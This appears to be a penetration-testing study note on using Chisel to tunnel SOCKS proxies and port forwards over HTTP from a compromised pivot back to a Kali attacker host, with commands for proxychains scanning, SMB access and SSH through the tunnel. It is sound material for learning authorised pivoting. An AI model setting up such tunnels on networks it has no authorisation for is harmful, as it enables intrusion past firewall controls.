# Chisel

## When

The pivot can only make HTTP(S) connections out, and you need a SOCKS proxy or a port forward through it.

## Goal

Tunnel TCP inside HTTP, so traffic passes a firewall that allows only web traffic.

## How it works

One Go binary, two roles. The **pivot is the client** (it makes the outbound HTTP connection); **Kali is the server** (it must be reachable).

```text
Kali (server)  ←── HTTP/WebSocket ──→  pivot (client)  ──→  internal network
```

> Encryption is always on, via the SSH protocol. The server prints a key fingerprint at startup; the client can pin it with `--fingerprint`.

## Install

```shell
# Kali
sudo apt install chisel
```

> Or download a release from GitHub. The Linux builds are `.gz`: `gunzip chisel_*_linux_amd64.gz` before serving. The Windows build is already an `.exe`.

## Reverse SOCKS — the usual choice

**On Kali:**

```shell
chisel server --port <port> --reverse
```

> `--reverse` is required: without it the client's `R:` remotes are rejected.

**On the pivot:**

```shell
chisel client <kali-ip>:<port> R:socks
```

> `R:socks` listens on **`127.0.0.1:1080` on Kali** and exits through the client's network. Nothing listens on the pivot.

**On Kali:**

```shell
ss -ntplu | grep 1080
```

```shell
# /etc/proxychains4.conf
socks5 127.0.0.1 1080
```

```shell
proxychains nxc smb <internal-ip> -u <user> -p '<pass>'
proxychains nmap -sT -Pn -p 445 <internal-ip>
```

> The SOCKS proxy is on Kali, so proxychains points at `127.0.0.1`. `nmap` needs `-sT`.

## Reverse port forward — one port

```shell
chisel client <kali-ip>:<port> R:127.0.0.1:4455:<target-ip>:445
```

> Syntax: `R:<local-interface>:<local-port>:<remote-host>:<remote-port>`. Kali listens on `127.0.0.1:4455`; the connection is forwarded through the pivot to `<target-ip>:445`, resolved **from the pivot**.

```shell
chisel client <kali-ip>:<port> R:0.0.0.0:4455:<target-ip>:445
```

> `0.0.0.0` exposes the port to Kali's network. Use it only when another host must reach the tunnel.

```shell
smbclient -p 4455 -L //127.0.0.1/ -U '<user>%<pass>'
```

> Connect to `127.0.0.1:4455` on Kali.

## Forward SOCKS — the opposite direction

```shell
chisel server --port <port> --socks5
```

```shell
chisel client <kali-ip>:<port> socks
```

> `socks` (no `R:`) listens on the **client's** `127.0.0.1:1080` and exits through the **server's** network. Rarely what you want on a pivot — the reverse form is the usual one.

## SSH through the tunnel

```shell
ssh -o ProxyCommand='chisel client <kali-ip>:<port> stdio:%h:%p' <user>@<target-ip>
```

> Native `stdio:` mode: SSH over HTTP with no SOCKS proxy. `%h` and `%p` are expanded by ssh.

```shell
ssh -o ProxyCommand='ncat --proxy-type socks5 --proxy 127.0.0.1:1080 %h %p' <user>@<target-ip>
```

> The SOCKS variant, when `R:socks` is already running. Needs `ncat` from `nmap`; plain `nc` uses `-X 5 -x 127.0.0.1:1080`.

## Useful options

```text
server --port <port>        HTTP listening port (default 8080)
server --reverse            allow R: remotes
server --socks5             allow forward `socks` remotes
server --auth user:pass     require authentication
server --keyfile <file>     fixed key, stable fingerprint
client --fingerprint <fp>   pin the server key
client --auth user:pass     authenticate
client --keepalive 25s      survive proxies that close idle connections
client -v                   verbose
```

```shell
chisel server --port 8080 --reverse --auth user:pass
```

```shell
chisel client --auth user:pass <kali-ip>:8080 R:socks
```

## Debug

```shell
ss -ntplu | grep <port>
```

> Is the server listening on Kali? Is the SOCKS port up after the client connects?

```shell
sudo tcpdump -nvvvXi any tcp port <port>
```

> `any`, not `tun0`: the tunnel may not travel over the VPN interface.

```shell
chisel client -v <kali-ip>:<port> R:socks
```

> Shows the handshake and the tunnel setup — the fastest way to see why a connection is refused.

## Common mistakes

```text
Server without --reverse        → client's R:socks is rejected
Server on pivot, client on Kali → backwards: the pivot must be the client
R:socks expected on the pivot   → it listens on Kali's 127.0.0.1:1080
proxychains pointing at pivot   → the SOCKS proxy is on Kali
nmap -sS over proxychains       → use -sT
tcpdump -i tun0                 → wrong interface, use any
Serving the .gz release as-is   → gunzip first
No --fingerprint                → no protection against a rogue server
```

## Next

| Finding | Go to |
| --- | --- |
| SOCKS proxy on Kali | `proxychains <command>` |
| One port forwarded | connect to `127.0.0.1:<local-port>` |
| DNS only egress | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/DNS Tunneling\|DNS Tunneling]] |
| Need a full subnet | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling|HTTP Tunneling]] — the full note
- [[OSCP/TTP/🔀 Lateral Movement/Playbook|Playbook]]
- [[OSCP/TTP/🔀 Lateral Movement/Checklist|Checklist]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Proxychains|Proxychains]]

## References

- https://github.com/jpillora/chisel
- https://github.com/jpillora/chisel/releases
